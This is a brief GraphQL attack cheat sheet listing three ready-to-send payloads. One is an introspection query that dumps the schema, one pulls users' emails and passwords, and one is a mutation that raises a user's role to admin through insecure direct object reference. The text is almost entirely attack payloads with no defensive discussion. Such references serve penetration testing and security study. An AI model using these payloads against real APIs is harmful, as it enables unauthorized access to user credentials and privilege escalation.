# GraphQL Attacks Reference
Tags: GraphQL, introspection, mutation, query, schema, API

## Introspection
- `POST /graphql {"query":"{__schema{types{name fields{name}}}}"}`

## Query Sensitive Fields
- `{"query":"{users{id email password role}}"}`

## Mutation IDOR
- `{"query":"mutation{updateUser(id:1, role:\"admin\")}"}`
